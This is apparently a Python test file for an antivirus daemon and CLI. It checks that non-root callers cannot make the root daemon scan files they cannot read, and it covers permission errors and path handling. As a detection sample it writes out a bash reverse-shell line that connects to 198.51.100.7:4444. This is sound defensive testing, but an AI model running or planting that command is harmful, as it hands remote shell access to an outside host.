"""
tests/test_ipc_scan_needs_root.py
=================================
O daemon (root) escaneava qualquer caminho a pedido de quem está no grupo
ek-protection e devolvia nome e SHA-256 de arquivo que essa pessoa não lê
(ERP #25, 2026-12-19). Agora só o root escaneia pelo socket; sem root o
``ekp scan`` roda no próprio processo, com as permissões de quem chamou.
"""

from __future__ import annotations

import json
import os
import sqlite3
from pathlib import Path
from typing import Iterator

import pytest
from typer.testing import CliRunner

from ekprotection.cli.app import app
from ekprotection.daemon import IPCClient
from ekprotection.scanner.engine import ScanEngine

from .test_ipc_privilege import OTHER_UID, _as_uid, _call, server, world  # noqa: F401

REVERSE_SHELL = "#!/bin/sh\nbash -i >& /dev/tcp/198.51.100.7/4444 0>&1\n"  # só texto

needs_non_root = pytest.mark.skipif(
    os.geteuid() == 0, reason="root lê arquivo 000: a negação não acontece")


class TestDaemonRefusesScan:
    @pytest.mark.asyncio
    @pytest.mark.parametrize("uid", [OTHER_UID, None])
    @pytest.mark.parametrize("cmd,kwargs", [
        ("scan_file", {}), ("scan_quick", {}), ("scan_full", {}), ("scan_paths", {}),
    ])
    async def test_nothing_about_the_file_leaves_the_daemon(
        self, world, server, monkeypatch, uid, cmd, kwargs,  # noqa: F811
    ) -> None:
        scanner = world["engine"].get_subsystem("scanner")
        scanner.config.set("scanner.quick_scan_paths", [str(world["watch"])])
        scanner.config.set("monitor.paths", [str(world["watch"])])
        read: list[str] = []
        monkeypatch.setattr(
            ScanEngine, "_scan_file_inner",
            lambda self, path, rules=None: read.append(path))
        _as_uid(monkeypatch, uid)
        if cmd == "scan_file":
            kwargs = {"path": world["target"]}
        elif cmd == "scan_paths":
            kwargs = {"paths": [str(world["watch"])]}

        resp = await _call(lambda: IPCClient(world["sock"]).send(cmd, **kwargs))

        assert resp["ok"] is False and resp["needs_root"] is True
        assert "alvo.bin" not in json.dumps(resp)
        assert read == []

    @pytest.mark.asyncio
    async def test_scan_refusal_is_not_logged_as_attack(
        self, world, server, monkeypatch, caplog,  # noqa: F811
    ) -> None:
        _as_uid(monkeypatch, OTHER_UID)
        await _call(lambda: IPCClient(world["sock"]).send("scan_file", path=world["target"]))
        assert "recusado" not in caplog.text


@pytest.fixture
def cli(tmp_path: Path, monkeypatch: pytest.MonkeyPatch) -> Iterator[dict]:
    """CLI sem daemon acessível por padrão; arquivos e banco dentro do tmp."""
    monkeypatch.setenv("EKP_DATA_DIR", str(tmp_path / "data"))
    cfg = tmp_path / "config.yaml"
    cfg.write_text(
        f"daemon: {{socket_path: {tmp_path}/s.sock}}\n"
        f"signatures: {{db_path: {tmp_path}/lib/signatures.db}}\n")
    cfg.chmod(0o600)
    home = tmp_path / "home"
    home.mkdir()
    sample = home / "amostra.sh"
    sample.write_text(REVERSE_SHELL)
    closed = tmp_path / "fechado"
    closed.mkdir()
    (closed / "app.env").write_text("SENHA=falsa\n")
    (tmp_path / "lib").mkdir()

    def run(*args: str):
        return CliRunner().invoke(app, ["scan", *args, "--config", str(cfg)])

    yield {"run": run, "home": home, "sample": sample, "closed": closed,
           "lib": tmp_path / "lib"}
    for p in (closed, tmp_path / "lib"):
        p.chmod(0o700)


def _daemon_refuses(monkeypatch: pytest.MonkeyPatch) -> None:
    refusal = {"ok": False, "error": "Comando exige root.", "needs_root": True}
    monkeypatch.setattr(IPCClient, "is_alive", lambda self: True)
    monkeypatch.setattr(IPCClient, "send", lambda self, cmd, **kw: refusal)


class TestCliWithoutRoot:
    def test_scan_file_falls_back_to_local_scan(self, cli, monkeypatch) -> None:
        _daemon_refuses(monkeypatch)
        res = cli["run"]("file", str(cli["sample"]), "--json")
        assert res.exit_code == 1
        assert '"crítico"' in res.stdout
        assert "exige root" not in res.output

    def test_other_daemon_error_is_still_shown(self, cli, monkeypatch) -> None:
        _daemon_refuses(monkeypatch)
        monkeypatch.setattr(
            IPCClient, "send", lambda self, cmd, **kw: {"ok": False, "error": "quebrou"})
        res = cli["run"]("file", str(cli["sample"]))
        assert res.exit_code == 1 and "quebrou" in res.output

    @needs_non_root
    @pytest.mark.parametrize("args", [("file",), ("paths",)])
    def test_unreadable_signature_db_still_scans(self, cli, args) -> None:
        cli["lib"].chmod(0o000)
        target = cli["sample"] if args == ("file",) else cli["home"]
        res = cli["run"](*args, str(target), "--json")
        assert res.exit_code == 1, res.output
        assert "Sem acesso ao banco" in res.stderr
        json.loads(res.stdout)   # o aviso não suja o JSON

    def test_broken_signature_db_stays_loud(self, cli) -> None:
        # Dá pra ler e gravar: é banco quebrado, não falta de permissão.
        (cli["lib"] / "signatures.db").write_bytes(b"lixo" * 100)
        res = cli["run"]("file", str(cli["sample"]))
        assert isinstance(res.exception, sqlite3.DatabaseError)

    def test_signatures_command_without_access(self, cli) -> None:
        if os.geteuid() == 0:
            pytest.skip("root lê tudo")
        cli["lib"].chmod(0o000)
        res = cli["run"]("signatures")
        assert res.exit_code == 2 and "Traceback" not in res.output


class TestRelativePathsToDaemon:
    """O daemon roda em outra pasta: o CLI tem que mandar caminho absoluto."""

    @pytest.mark.asyncio
    @pytest.mark.parametrize("args,found", [
        (("file", "amostra.sh"), '"crítico"'),
        (("paths", "."), '"threats_found": 1'),
    ])
    async def test_relative_path_is_the_callers(
        self, world, server, monkeypatch, tmp_path, args, found,  # noqa: F811
    ) -> None:
        cfg = tmp_path / "cli.yaml"
        cfg.write_text(f"daemon: {{socket_path: {world['sock']}}}\n")
        cfg.chmod(0o600)
        world["engine"].get_subsystem("scanner")._sig_db.lookup.return_value = {
            "name": "Teste.Critico", "threat_type": "Teste",
            "severity": "crítico", "source": "teste"}
        caller, daemon_cwd = tmp_path / "quem-chama", tmp_path / "pasta-do-daemon"
        caller.mkdir()
        daemon_cwd.mkdir()
        (caller / "amostra.sh").write_text(REVERSE_SHELL)
        monkeypatch.chdir(caller)
        _as_uid(monkeypatch, 0)
        sent: list[str] = []
        real = server._engine.get_subsystem("scanner").scan_file

        def from_daemon_cwd(path, *a, **kw):
            sent.append(str(path))
            return real(path, *a, **kw)

        server._engine.get_subsystem("scanner").scan_file = from_daemon_cwd

        res = await _call(lambda: CliRunner().invoke(
            app, ["scan", *args, "--json", "--config", str(cfg)]))

        assert res.exit_code == 1, res.output
        assert found in res.stdout
        assert sent and all(os.path.isabs(p) for p in sent)


@needs_non_root
class TestCliDeniedPaths:
    @pytest.mark.parametrize("mode", [0o000, 0o600])
    def test_file_inside_closed_dir(self, cli, mode) -> None:
        cli["closed"].chmod(mode)
        res = cli["run"]("file", str(cli["closed"] / "app.env"))
        assert res.exit_code == 2
        assert "Sem permissão" in res.output

    def test_file_without_read_bit_is_not_clean(self, cli) -> None:
        cli["sample"].chmod(0o000)
        res = cli["run"]("file", str(cli["sample"]))
        assert res.exit_code == 2

    def test_explicit_denied_dir(self, cli) -> None:
        cli["closed"].chmod(0o000)
        res = cli["run"]("paths", str(cli["closed"]))
        assert res.exit_code == 2 and "Sem permissão" in res.output

    def test_denied_dir_does_not_hide_the_rest(self, cli) -> None:
        cli["closed"].chmod(0o000)
        res = cli["run"]("paths", str(cli["closed"]), str(cli["home"]))
        assert res.exit_code == 1 and "Sem permissão" in res.output

    @pytest.mark.parametrize("mode", [0o000, 0o600])
    def test_closed_subdir_does_not_break_the_walk(self, cli, mode) -> None:
        sub = cli["home"] / "sub"
        sub.mkdir()
        (sub / "x").write_text("x\n")
        sub.chmod(mode)
        try:
            res = cli["run"]("paths", str(cli["home"]))
        finally:
            sub.chmod(0o700)
        assert res.exit_code == 1, res.output
